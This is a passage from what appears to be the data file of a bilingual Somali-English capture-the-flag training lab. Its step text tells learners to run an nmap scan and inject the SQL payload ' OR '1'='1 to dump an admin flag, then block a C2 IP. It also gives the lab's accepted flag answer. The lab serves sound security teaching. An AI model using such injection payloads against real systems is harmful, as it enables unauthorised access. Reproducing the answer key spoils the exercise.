            so: 'Marxaladda 1 ee midigta ku qor "nmap -sV 10.10.9.50", kadibna Marxaladda 2 ku tijaabi \' OR \'1\'=\'1 si aad u soo saarto calanka GAASHAAN{...} ee admin_root.',
            en: 'Run "nmap -sV 10.10.9.50" in Phase 1 on the right, then switch to Phase 2 and inject \' OR \'1\'=\'1 to dump the admin_root flag.',
          },
          codeSnippet: "nmap -sV 10.10.9.50  -->  ' OR '1'='1",
        },
        {
          stepNumber: 2,
          title: {
            so: 'Marxaladda 3 & 4 — Xaqiijinta & Xannibaadda 198.51.100.77',
            en: 'Step 2 — Verify Boss Flag & Block C2 IP in SIEM',
          },
          body: {
            so: 'Geli calanka Marxaladda 3 si aad u xaqiijiso, kadibna Marxaladda 4 geli 198.51.100.77 si aad u xannibto xatooyada xogta.',
            en: 'Confirm the extracted flag in Phase 3, then enter 198.51.100.77 in Phase 4 to deploy the firewall containment rule.',
          },
        },
        {
          stepNumber: 3,
          title: {
            so: 'Gudbinta Calanka Ugu Dambeeya (+150 XP)',
            en: 'Step 3 — Submit Final Boss Flag (+150 XP)',
          },
          body: {
            so: 'Ku qor calanka GAASHAAN{...} sanduuqa hoose oo guji "Hubi" (Check) si aad u xirto qolka Boss-ka.',
            en: 'Paste the GAASHAAN{...} flag into the answer box below and click Check to earn +150 XP and complete Operation Blackout.',
          },
        },
      ],
      questions: [
        {
          id: 'q-cap-flag',
          prompt: {
            so: 'Waa maxay calanka ugu dambeeya ee Boss-ka ee laga helay mashiinka titan-core-01?',
            en: 'What is the final Boss Flag extracted from titan-core-01?',
          },
          placeholder: {
            so: 'GAASHAAN{____________________}',
            en: 'GAASHAAN{____________________}',
          },
          acceptedAnswers: ['GAASHAAN{b0ss_ch41n_pwn3d_2026}'],
          hint: {
            so: 'Orod Nmap Marxaladda 1, kadibna samee SQLi Marxaladda 2 ee konsoolka midigta.',
            en: 'Run Nmap in Phase 1, then run SQLi in Phase 2 inside the Boss console on the right.',
          },
          xpReward: 150,
          isFlagQuestion: true,
        },
      ],
      includesFlagBox: true,
    },
  ],
};
